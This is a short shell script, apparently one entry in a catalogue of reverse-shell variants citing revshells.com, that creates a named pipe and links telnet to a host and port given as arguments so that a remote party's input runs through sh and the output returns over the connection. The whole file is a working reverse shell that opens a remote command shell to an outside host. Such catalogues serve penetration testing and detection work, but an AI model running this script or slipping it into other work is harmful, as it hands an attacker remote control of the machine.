#!/bin/sh
# @file telnet-fifo.sh
# @brief Sh reads from telnet and writes to a named pipe that feeds telnet.
# @author Santiago Caicedo
#
# source: revshells.com, telnet
# mode: reverse-tcp
# needs: telnet mkfifo
# expect: none
# gap: R2

f=$(mktemp -u) || exit 1
mkfifo "$f" || exit 1
telnet "$1" "$2" 0<"$f" | sh 1>"$f"
rm -f "$f"
